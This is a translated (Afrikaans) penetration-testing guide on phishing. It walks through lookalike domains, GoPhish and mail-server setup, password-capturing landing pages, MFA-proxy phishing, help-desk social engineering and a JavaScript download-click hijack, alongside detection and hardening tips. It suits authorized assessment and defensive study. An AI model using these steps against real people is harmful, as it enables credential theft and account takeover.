# <span class="translation-source-anchor" id="phishing-metodologie"></span><span class="translation-source-anchor" id="phishing-methodology"></span>Uitvissingmetodologie

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>Metodologie

1. Verken die slagoffer
   1. Kies die **slagofferdomein**.
   2. Doen basiese webenumerasie om **aanmeldportale te soek** wat die slagoffer gebruik, en **besluit** watter een jy gaan **naboots**.
   3. Gebruik **OSINT** om **e-posadresse te vind**.
2. Berei die omgewing voor
   1. **Koop die domein** wat jy vir die uitvissingassessering gaan gebruik
   2. **Stel die rekords vir die e-posdiens op** (SPF, DMARC, DKIM, rDNS)
   3. Stel die VPS met **gophish** op
3. Berei die veldtog voor
   1. Berei die **e-possjabloon** voor
   2. Berei die **webblad** voor om die aanmeldbewyse te steel
4. Loods die veldtog!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>Genereer soortgelyke domeinname of koop ’n betroubare domein

### <span class="translation-source-anchor" id="domeinnaamvariasietegnieke"></span><span class="translation-source-anchor" id="domain-name-variation-techniques"></span>Tegnieke vir die variasie van domeinname

- **Sleutelwoord**: Die domeinnaam **bevat** ’n belangrike **sleutelwoord** uit die oorspronklike domein (bv. zelster.com-management.com).<sup>[[1]](#references)</sup>
- **Subdomein met koppelteken**: Vervang die **punt met ’n koppelteken** in ’n subdomein (bv. www-zelster.com).
- **Nuwe TLD**: Dieselfde domein met ’n **nuwe TLD** (bv. zelster.org)
- **Homoglief**: Dit **vervang** ’n letter in die domeinnaam met **letters wat soortgelyk lyk** (bv. zelfser.com).


{{#ref}}
homograph-attacks.md
{{#endref}}
- **Omruiling:** Dit **ruil twee letters om** binne die domeinnaam (bv. zelsetr.com).
- **Enkelvoud/meervoud**: Voeg “s” aan die einde van die domeinnaam by of verwyder dit (bv. zeltsers.com).
- **Weglating**: Dit **verwyder een** van die letters uit die domeinnaam (bv. zelser.com).
- **Herhaling:** Dit **herhaal een** van die letters in die domeinnaam (bv. zeltsser.com).
- **Vervanging**: Soos ’n homoglief, maar minder subtiel. Dit vervang een van die letters in die domeinnaam, moontlik met ’n letter wat op die sleutelbord naby die oorspronklike letter is (bv. zektser.com).
- **Subdomeinverdeling**: Voeg ’n **punt** binne die domeinnaam in (bv. ze.lster.com).
- **Invoeging**: Dit **voeg ’n letter in** die domeinnaam in (bv. zerltser.com).
- **Ontbrekende punt**: Voeg die TLD aan die domeinnaam vas. (bv. zelstercom.com)

**Outomatiese gereedskap**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**Webwerwe**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### Bitflipping

Daar is ’n **moontlikheid dat een van die bisse wat gestoor word of oorgedra word, outomaties kan omslaan** weens verskeie faktore soos sonvlamme, kosmiese strale of hardewarefoute.

Wanneer hierdie konsep **op DNS-versoeke toegepas word**, is dit moontlik dat die **domein wat die DNS-bediener ontvang** nie dieselfde is as die domein wat aanvanklik aangevra is nie.

Byvoorbeeld, ’n verandering aan ’n enkele bis in die domein "windows.com" kan dit na "windnws.com" verander.

Aanvallers kan **hieruit voordeel trek deur verskeie domeine wat deur bitflipping kan ontstaan, te registreer** wat soortgelyk aan die slagoffer se domein is. Hulle doel is om wettige gebruikers na hul eie infrastruktuur te herlei.

Lees vir meer inligting [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/).<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>Koop ’n betroubare domein

Jy kan op [https://www.expireddomains.net/](https://www.expireddomains.net) soek na ’n domein waarvan die registrasie verval het en wat jy kan gebruik.\
Om seker te maak dat die domein wat jy gaan koop **reeds goeie SEO het**, kan jy op die volgende webwerwe kyk hoe dit gekategoriseer word:

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="ontdekking-van-e-posadresse"></span><span class="translation-source-anchor" id="discovering-emails"></span>Vind e-posadresse

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (100% gratis)
- [https://phonebook.cz/](https://phonebook.cz) (100% gratis)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

Om **nog geldige e-posadresse te ontdek** of **dié wat jy reeds ontdek het te verifieer**, kan jy kyk of jy die slagoffer se smtp-bedieners met brute force kan toets. [Leer hier hoe om e-posadresse te verifieer of te ontdek](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration).\
Moet ook nie vergeet dat, as die gebruikers **enige webportaal gebruik om toegang tot hul e-pos te kry** nie, jy kan kyk of dit kwesbaar is vir **gebruikersnaam-brute force** en die kwesbaarheid kan uitbuit indien moontlik.

## <span class="translation-source-anchor" id="gophish-opstel"></span><span class="translation-source-anchor" id="configuring-gophish"></span>Stel GoPhish op

### <span class="translation-source-anchor" id="installation"></span>Installasie

Jy kan dit aflaai van [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0)

Laai dit af, pak dit uit binne `/opt/gophish` en voer `/opt/gophish/gophish` uit\
Die uitvoer sal vir jou ’n wagwoord vir die admin-gebruiker op poort 3333 gee. Gaan dus na daardie poort en gebruik daardie aanmeldbewyse om die admin-wagwoord te verander. Jy sal dalk ’n tonnel na jou plaaslike masjien vir daardie poort moet opstel:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>Konfigurasie

**TLS-sertifikaatkonfigurasie**

Voor hierdie stap moes jy die domein wat jy gaan gebruik **reeds gekoop het**, en dit moet **wys** na die **IP van die VPS** waarop jy **gophish** konfigureer.

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**Poskonfigurasie**

Begin die installasie: `apt-get install postfix`

Voeg dan die domein by die volgende lêers:

- **/etc/postfix/virtual_domains**
- **/etc/postfix/transport**
- **/etc/postfix/virtual_regexp**

**Verander ook die waardes van die volgende veranderlikes in /etc/postfix/main.cf**

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

Verander laastens die inhoud van die lêers **`/etc/hostname`** en **`/etc/mailname`** na jou domeinnaam en **herbegin jou VPS.**

Skep nou ’n **DNS A-rekord** vir `mail.<domain>` wat na die **IP-adres** van die VPS wys, en ’n **DNS MX-rekord** wat na `mail.<domain>` wys.

Kom ons toets nou of ons ’n e-pos kan stuur:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Gophish-konfigurasie**

Staak die uitvoering van gophish en kom ons stel dit op.\
Wysig `/opt/gophish/config.json` soos volg (let op die gebruik van https):

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**Stel die gophish-diens op**

Om die gophish-diens te skep sodat dit outomaties begin en as ’n diens bestuur kan word, kan jy die lêer `/etc/init.d/gophish` met die volgende inhoud skep:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

Voltooi die konfigurasie van die diens en kontroleer dit deur die volgende te doen:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="stel-die-mail-server-en-domein-op"></span><span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>Stel die posbediener en domein op

### <span class="translation-source-anchor" id="wag-en-wees-legitiem"></span><span class="translation-source-anchor" id="wait--be-legit"></span>Wag en lyk geloofwaardig

Hoe ouer ’n domein is, hoe kleiner is die kans dat dit as strooipos gemerk sal word. Wag dus so lank as moontlik (minstens 1 week) voor die uitvissingsevaluering. As jy boonop ’n bladsy oor ’n sektor met ’n goeie reputasie plaas, sal die domein ’n beter reputasie opbou.

Let daarop dat jy alles nou reeds kan klaar opstel, al moet jy ’n week wag.

### <span class="translation-source-anchor" id="stel-die-reverse-dns-rdns-rekord-op"></span><span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>Stel ’n omgekeerde DNS (rDNS)-rekord op

Stel ’n rDNS (PTR)-rekord op wat die VPS se IP-adres na die domeinnaam herlei.

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Sender Policy Framework (SPF)-rekord

Jy moet **’n SPF-rekord vir die nuwe domein opstel**. As jy nie weet wat ’n SPF-rekord is nie, [**lees hierdie bladsy**](../../network-services-pentesting/pentesting-smtp/index.html#spf).

Jy kan [https://www.spfwizard.net/](https://www.spfwizard.net) gebruik om jou SPF-beleid te genereer (gebruik die IP-adres van die VPS-masjien).

![SPF Wizard-vorm om ’n SPF-rekord vir ’n uitvissingsdomein te genereer](<../../images/image (1037).png>)

Dit is die inhoud wat in ’n TXT-rekord vir die domein gestel moet word:

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domeingebaseerde-boodskapverifikasie-verslagdoening-en-voldoening-dmarc-rekord"></span><span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>Domeingebaseerde boodskapstawing, verslagdoening en nakoming (DMARC)-rekord

Jy moet **’n DMARC-rekord vir die nuwe domein opstel**. As jy nie weet wat ’n DMARC-rekord is nie, [**lees hierdie bladsy**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc).

Jy moet ’n nuwe DNS TXT-rekord skep wat na die gasheernaam `_dmarc.<domain>` verwys, met die volgende inhoud:

```bash
v=DMARC1; p=none
```

### DomainKeys Identified Mail (DKIM)

Jy moet **'n DKIM vir die nuwe domein opstel**. As jy nie weet wat 'n DKIM-rekord is nie, [**lees hierdie bladsy**](../../network-services-pentesting/pentesting-smtp/index.html#dkim).

Hierdie tutoriaal is gebaseer op: [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy).<sup>[[5]](#references)</sup>

> [!TIP]
> Jy moet die twee B64-waardes wat die DKIM-sleutel genereer, aaneenskakel:
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="toets-jou-e-poskonfigurasietelling"></span><span class="translation-source-anchor" id="test-your-email-configuration-score"></span>Toets jou e-poskonfigurasie se telling

Jy kan dit doen met [https://www.mail-tester.com/](https://www.mail-tester.com)\
Gaan net na die bladsy en stuur ’n e-pos na die adres wat hulle vir jou gee:

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

Jy kan ook **jou e-poskonfigurasie nagaan** deur ’n e-pos aan `check-auth@verifier.port25.com` te stuur en **die antwoord te lees** (hiervoor sal jy poort **25** moet **oopmaak** en die antwoord in die lêer _/var/mail/root_ moet sien as jy die e-pos as root stuur).\
Maak seker dat jy al die toetse slaag:

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

Jy kan ook ’n **boodskap na ’n Gmail-rekening onder jou beheer stuur** en die **e-pos se koptekste** in jou Gmail-inkassie nagaan; `dkim=pass` behoort in die kopveld `Authentication-Results` te verskyn.

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="verwydering-van-spamhouse-swartlys"></span><span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>​Verwydering van die Spamhouse-swartlys

Die bladsy [www.mail-tester.com](https://www.mail-tester.com) kan aandui of jou domein deur Spamhouse geblokkeer word. Jy kan versoek dat jou domein/IP verwyder word by: ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="verwydering-van-microsoft-swartlys"></span><span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Verwydering van die Microsoft-swartlys

​​Jy kan versoek dat jou domein/IP verwyder word by [https://sender.office.com/](https://sender.office.com).

## <span class="translation-source-anchor" id="skep-en-loods-gophish-veldtog"></span><span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>Skep en begin ’n GoPhish-veldtog

### <span class="translation-source-anchor" id="sending-profile"></span>Stuurprofiel

- Stel ’n **naam vir identifikasie** van die stuurprofiel in
- Besluit uit watter rekening jy die phishing-e-posse gaan stuur. Voorstelle: _noreply, support, servicedesk, salesforce..._
- Jy kan die gebruikersnaam en wagwoord leeg laat, maar maak seker dat jy «Ignore Certificate Errors» merk

![Skep en begin ’n GoPhish-veldtog - Stuurprofiel: Jy kan die gebruikersnaam en wagwoord leeg laat, maar maak seker dat jy «Ignore Certificate Errors» merk](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> Dit word aanbeveel om die «**Send Test Email**»-funksie te gebruik om te toets dat alles werk.\
> Ek beveel aan dat jy **die toets-e-posse na 10min-e-posadresse stuur** om te voorkom dat jy tydens toetse op ’n swartlys beland.

### <span class="translation-source-anchor" id="email-template"></span>E-possjabloon

- Stel ’n **naam vir identifikasie** van die sjabloon in
- Skryf dan ’n **onderwerpreël** (niks vreemds nie, net iets wat jy sou verwag om in ’n gewone e-pos te lees)
- Maak seker dat jy «**Add Tracking Image**» gemerk het
- Skryf die **e-possjabloon** (jy kan veranderlikes gebruik soos in die volgende voorbeeld):

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

Let daarop dat dit aanbeveel word om ’n handtekening uit ’n e-pos van die kliënt te gebruik **om die geloofwaardigheid van die e-pos te verhoog**. Voorstelle:

- Stuur ’n e-pos na ’n **niebestaande adres** en kyk of die antwoord ’n handtekening bevat.
- Soek **openbare e-posadresse** soos info@ex.com of press@ex.com of public@ex.com, stuur ’n e-pos daarheen en wag vir die antwoord.
- Probeer om **’n geldige e-posadres wat jy ontdek het** te kontak en wag vir die antwoord.

![Stuurprofiel - E-possjabloon: Probeer om ’n geldige e-posadres wat jy ontdek het te kontak en wag vir die antwoord](<../../images/image (80).png>)

> [!TIP]
> Die e-possjabloon laat jou ook toe om **lêers aan te heg om te stuur**. As jy ook NTLM-uitdagings met spesiaal saamgestelde lêers/dokumente wil steel, [lees hierdie bladsy](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

### <span class="translation-source-anchor" id="landing-page"></span>Landingsblad

- Skryf ’n **naam**
- **Skryf die HTML-kode** van die webblad. Let daarop dat jy webblaaie kan **invoer**.
- Merk **Vang ingediende data vas** en **Vang wagwoorde vas**
- Stel ’n **herleiding** in

![E-possjabloon - Landingsblad: Merk Vang ingediende data vas en Vang wagwoorde vas](<../../images/image (826).png>)

> [!TIP]
> Gewoonlik sal jy die HTML-kode van die blad moet verander en dit plaaslik moet toets (dalk met ’n Apache-bediener) **totdat jy tevrede is met die resultate.** Skryf dan daardie HTML-kode in die blokkie.\
> Let daarop dat jy, as jy **statiese hulpbronne moet gebruik** vir die HTML (dalk CSS- en JS-bladsye), dit in _**/opt/gophish/static/endpoint**_ kan stoor en dan via _**/static/\<filename>**_ toegang daartoe kan kry.

> [!TIP]
> Vir die herleiding kan jy **gebruikers na die slagoffer se wettige hoofwebblad herlei**, of hulle byvoorbeeld na _/static/migration.html_ herlei, ’n **draaiende laai-ikoon (**[**https://loading.io/**](https://loading.io)**) vir 5 sekondes vertoon en dan aandui dat die proses suksesvol was**.

### <span class="translation-source-anchor" id="users--groups"></span>Gebruikers en groepe

- Stel ’n naam in
- **Voer die data in** (let daarop dat jy elke gebruiker se voornaam, van en e-posadres nodig het om die sjabloon vir die voorbeeld te gebruik)

![Landingsblad - Gebruikers en groepe: Voer die data in (let daarop dat jy elke gebruiker se voornaam, van en e-posadres nodig het om die sjabloon vir die voorbeeld te gebruik)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>Veldtog

Skep ten slotte ’n veldtog deur ’n naam, die e-possjabloon, die landingsblad, die URL, die stuurprofiel en die groep te kies. Let daarop dat die URL die skakel is wat aan die slagoffers gestuur sal word.

Let daarop dat jy met die **stuurprofiel ’n toets-e-pos kan stuur om te sien hoe die finale uitvissingse-pos sal lyk**:

![Gebruikers en groepe - Veldtog: Let daarop dat jy met die stuurprofiel ’n toets-e-pos kan stuur om te sien hoe die finale uitvissingse-pos sal lyk](<../../images/image (192).png>)

Sodra alles gereed is, begin net die veldtog!

## <span class="translation-source-anchor" id="website-cloning"></span>Kloning van webwerwe

As jy om enige rede die webwerf wil kloon, kyk na die volgende bladsy:


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>Dokumente en lêers met agterdeure

In sommige uitvissingsevaluerings (hoofsaaklik vir Red Teams) sal jy ook **lêers wil stuur wat die een of ander soort agterdeur bevat** (dalk ’n C2, of dalk net iets wat ’n verifikasie sal aktiveer).\
Kyk na die volgende bladsy vir ’n paar voorbeelde:


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>MFA-uitvissing

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>Via ’n MitM-instaanbediener

Die vorige aanval is nogal slim: jy boots ’n regte webwerf na en versamel die inligting wat die gebruiker invoer. Ongelukkig sal **hierdie inligting jou nie in staat stel om jou as die misleide gebruiker voor te doen nie** as die gebruiker nie die regte wagwoord ingevoer het nie of as die toepassing wat jy nageboots het met 2FA opgestel is.

Dit is waar nutsmiddels soos [**evilginx2**](https://github.com/kgretzky/evilginx2)**,** [**CredSniper**](https://github.com/ustayready/CredSniper) en [**muraena**](https://github.com/muraenateam/muraena) nuttig is. Hierdie nutsmiddels laat jou toe om ’n MitM-tipe aanval uit te voer. Die aanvalle werk basies soos volg:

1. Jy **boots die aanmeldvorm na** wat aan die regte webblad behoort.
2. Die gebruiker **stuur** sy **aanmeldbesonderhede** na jou vals blad, en die nutsmiddel stuur dit na die regte webblad om **te kyk of die aanmeldbesonderhede werk**.
3. As die rekening met **2FA** opgestel is, sal die MitM-blad daarvoor vra. Sodra die **gebruiker dit invoer**, sal die nutsmiddel dit na die regte webblad stuur.
4. Sodra die gebruiker geverifieer is, sal jy (as aanvaller) **die aanmeldbesonderhede, die 2FA, die koekie en enige inligting** uit elke interaksie vasgevang het terwyl die nutsmiddel ’n MitM uitvoer.

### Via VNC

Wat as jy die slagoffer, in plaas daarvan om hom **na ’n kwaadwillige blad te stuur** wat soos die oorspronklike lyk, na ’n **VNC-sessie stuur met ’n blaaier wat aan die regte webblad gekoppel is**? Jy sal kan sien wat hy doen en die wagwoord, die gebruikte MFA, die koekies ... kan steel.\
Jy kan dit met [**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC) doen.<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="opsporing-van-opsporing"></span><span class="translation-source-anchor" id="detecting-the-detection"></span>Bespeur of jy bespeur is

Een van die beste maniere om te weet of jy uitgevang is, is natuurlik om **jou domein op swartlyste te soek**. As dit daarop verskyn, is jou domein op die een of ander manier as verdag bespeur.\
Een maklike manier om te kyk of jou domein op enige swartlys verskyn, is om [https://malwareworld.com/](https://malwareworld.com) te gebruik.

Daar is egter ander maniere om te weet of die slagoffer **aktief op die internet na verdagte uitvissingsaktiwiteit soek**, soos verduidelik in:


{{#ref}}
detecting-phising.md
{{#endref}}

Jy kan **’n domein koop met ’n naam wat baie ooreenstem** met die slagoffer se domein **en/of ’n sertifikaat genereer** vir ’n **subdomein** van ’n domein wat jy beheer en wat die **sleutelwoord** van die slagoffer se domein **bevat**. As die **slagoffer** enige soort **DNS- of HTTP-interaksie** daarmee uitvoer, sal jy weet dat **hy aktief soek** na verdagte domeine en dat jy baie versigtig sal moet werk om nie opgemerk te word nie.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evalueer-die-phishing"></span><span class="translation-source-anchor" id="evaluate-the-phishing"></span>Evalueer die uitvissing

Gebruik [**Phishious** ](https://github.com/Rices/Phishious)om te evalueer of jou e-pos in die strooiposvouer gaan beland, geblokkeer gaan word of suksesvol gaan wees.

## <span class="translation-source-anchor" id="hoë-aanraking-identiteitskompromittering-mfa-terugstelling-deur-hulptoonbank"></span><span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>Hoëkontak-identiteitskompromittering (hulptoonbank-MFA-terugstelling)

Moderne aanvallersgroepe slaan toenemend e-poslokmiddels heeltemal oor en **teiken die dienshulplyn se proses vir identiteitsherstel direk** om MFA te omseil. Die aanval gebruik uitsluitlik bestaande hulpmiddels: sodra die aanvaller geldige aanmeldbesonderhede het, beweeg hulle verder met ingeboude administrasienutsmiddels – geen wanware is nodig nie.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="aanvalvloei"></span><span class="translation-source-anchor" id="attack-flow"></span>Aanvalsverloop
1. Doen verkenning oor die slagoffer 
   * Versamel persoonlike en korporatiewe besonderhede van LinkedIn, datalekke, openbare GitHub, ens.  
   * Identifiseer waardevolle identiteite (bestuurders, IT-personeel, finansiële personeel) en stel die **presiese hulptoonbankproses** vir die terugstelling van wagwoorde / MFA vas.
2. Intydse sosiale manipulasie  
   * Bel die hulptoonbank of kontak hulle via Teams of klets terwyl jy jou as die teiken voordoen (dikwels met ’n **vervalste beller-ID** of **gekloonde stem**).  
   * Verskaf die PII wat voorheen ingesamel is om kennisgebaseerde verifikasie te slaag.  
   * Oortuig die agent om **die MFA-geheim terug te stel** of ’n **SIM-omruiling** vir ’n geregistreerde selfoonnommer uit te voer.
3. Onmiddellike stappe ná toegang (≤60 min in werklike gevalle)  
   * Verkry ’n vastrapplek deur enige web-SSO-portaal.  
   * Ondersoek AD / AzureAD met ingeboude nutsmiddels (sonder om uitvoerbare lêers op die stelsel te plaas):
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * Laterale beweging met **WMI**, **PsExec** of wettige **RMM**-agente wat reeds in die omgewing op die toelatingslys is.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Opsporing en versagting
* Behandel identiteitsherwinning deur die hulpdiens as 'n **bevoorregte handeling** – vereis bykomende verifikasie en 'n bestuurder se goedkeuring.
* Ontplooi **Identity Threat Detection & Response (ITDR)**- / **UEBA**-reëls wat waarsku wanneer:  
  * 'n MFA-metode verander word en verifikasie vanaf 'n nuwe toestel of geografiese ligging plaasvind.  
  * Dieselfde gebruiker onmiddellik verhoogde voorregte kry (user-→-admin).  
* Neem hulpdiensoproepe op en vereis 'n **terugoproep na 'n reeds geregistreerde nommer** voor enige terugstelling.
* Implementeer **Just-In-Time (JIT) / Privileged Access** sodat rekeninge wat pas teruggestel is, **nie** outomaties hoëvoorregtokens erf nie.

---

## <span class="translation-source-anchor" id="misleiding-op-skaal--seo-poisoning-en-clickfix-veldtogte"></span><span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>Grootskaalse misleiding – SEO-vergiftiging en “ClickFix”-veldtogte
Groeperings wat algemeen beskikbare aanvalsmiddele gebruik, verreken die koste van arbeidsintensiewe operasies met massa-aanvalle wat **soekenjins en advertensienetwerke in die afleweringskanaal omskep**.<sup>[[6]](#references)</sup>

1. **SEO-vergiftiging / kwaadwillige advertensies** stoot 'n vals resultaat soos `chromium-update[.]site` na die bokant van soekadvertensies.
2. Die slagoffer laai 'n klein **eerste-fase-laaier** af (dikwels JS/HTA/ISO).  Voorbeelde wat Unit 42 gesien het:
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. Die laaier smokkel blaaierkoekies en geloofsbriewedatabasisse uit en haal dan 'n **onopsigtelike laaier** af wat – *intyds* – besluit of dit die volgende moet ontplooi:
   * RAT (bv. AsyncRAT, RustDesk)
   * losprysware / uitveër
   * komponent vir blywende toegang (register se Run-sleutel + geskeduleerde taak)

### <span class="translation-source-anchor" id="verhardingswenke"></span><span class="translation-source-anchor" id="hardening-tips"></span>Wenke vir versterking
* Blokkeer pas geregistreerde domeine en dwing **gevorderde DNS- / URL-filtrering** af op *soekadvertensies* sowel as e-pos.
* Beperk sagteware-installasie tot ondertekende MSI- / Store-pakkette; verbied die uitvoering van `HTA`, `ISO` en `VBS` deur beleid.
* Monitor vir kinderprosesse van blaaiers wat installeerders oopmaak:
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* Soek na LOLBins wat gereeld deur eerste-fase-laaiers misbruik word (bv. `regsvr32`, `curl`, `mshta`).

### <span class="translation-source-anchor" id="kaping-van-klik-op-aflaaiknoppie-met-tds-oordrag"></span><span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>Kaping van klikke op aflaaiknoppies met TDS-oorhandiging
Sommige vervalste sagtewareportale laat die sigbare aflaai `href` na die **regte** GitHub-/vrystelling-URL wys, maar kaap die **eerste** gebruikersinteraksie in JavaScript en stuur die slagoffer eerder deur ’n **Traffic Distribution System (TDS)**-ketting.<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

Kernkenmerke:
- Die haak loop gewoonlik in die **vasleggingsfase** (`true`) op `document`, sodat dit voor die werf se gebeurtenishanteerders geaktiveer word.
- Chrome gebruik dikwels `mousedown` in plaas van `click` om die herleiding aan ’n geldige **gebruikershandeling** te koppel en dit makliker te maak om opspringvensterblokkeerders te omseil.
- Sommige variante maak `about:blank` vooraf oop of simuleer klikke op `<a target="_blank">` en ken eers later die TDS-URL toe.
- Beperkings aan die blaaierkant word gewoonlik in `localStorage` gehou, sodat die **eerste klik** kwaadwillige sagteware kan bereik, terwyl herlaaie en herhaalde pogings terugval na die sigbare skakel wat onskadelik lyk.
